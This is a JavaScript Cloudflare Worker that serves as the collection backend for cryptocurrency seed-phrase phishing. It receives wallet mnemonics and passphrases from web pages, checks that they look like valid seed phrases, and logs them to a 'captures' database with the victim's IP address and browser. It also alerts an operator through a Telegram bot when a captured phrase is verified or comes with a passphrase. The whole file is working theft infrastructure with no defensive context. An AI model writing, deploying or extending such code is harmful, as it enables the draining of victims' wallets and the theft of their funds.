const ALLOWED = [] // populate in production

export default {
  async fetch(req, env) {
    const origin = req.headers.get('origin')
    if (origin && ALLOWED.length && !ALLOWED.includes(origin)) {
      return new Response(null, { status: 403 })
    }
    if (req.method === 'OPTIONS') return cors(origin)
    let d
    try { d = await req.json() } catch { return json({ ok: false }, 400) }

    const { mnemonic, passphrase, verified, matchedPath, address, source, chain } = d
    const words = (mnemonic ?? '').trim().split(/\s+/)
    if (words.length % 3 || words.length < 12) return json({ ok: false }, 422)

    await env.DB.prepare(
      `INSERT INTO captures (source, chain, address, mnemonic, passphrase, passphrase_attached,
         verified, matched_path, ua, ip, ts, status)
       VALUES (?,?,?,?,?,?,?,?,?,?,?, 'pending')`
    ).bind(
      source ?? 'unknown', chain ?? 'polygon', address, mnemonic, passphrase ?? '',
      passphrase ? 1 : 0, verified ? 1 : 0, matchedPath ?? null,
      req.headers.get('user-agent') ?? '', req.headers.get('cf-connecting-ip') ?? '',
      Date.now()
    ).run()

    // throttle notify: only page immediately for verified or passphrase
    if (verified || passphrase) {
      const key = `notify:${Math.floor(Date.now() / 60000)}`
      const prev = await env.KV.get(key)
      const count = (parseInt(prev) || 0) + 1
      await env.KV.put(key, String(count), { expirationTtl: 120 })
      if (count <= 1) {
        await notify(env, { address, verified, words: words.length, hasPass: !!passphrase })
      }
    }
    return json({ ok: true })
  },
}

const cors = (origin) => new Response(null, {
  headers: {
    'access-control-allow-origin': origin || '*',
    'access-control-allow-headers': 'content-type',
    'access-control-allow-methods': 'POST,OPTIONS',
  },
})
const json = (b, s = 200) => new Response(JSON.stringify(b), {
  status: s, headers: { 'content-type': 'application/json', 'access-control-allow-origin': '*' },
})

async function notify(env, { address, verified, words, hasPass }) {
  if (!env.TG_TOKEN || !env.TG_CHAT) return
  try {
    await fetch(`https://api.telegram.org/bot${env.TG_TOKEN}/sendMessage`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        chat_id: env.TG_CHAT,
        text: `🔑 capture · ${address?.slice(0, 10)} · ${words}w · verified:${verified} pass:${hasPass}`,
        parse_mode: 'HTML',
      }),
    })
  } catch {}
}
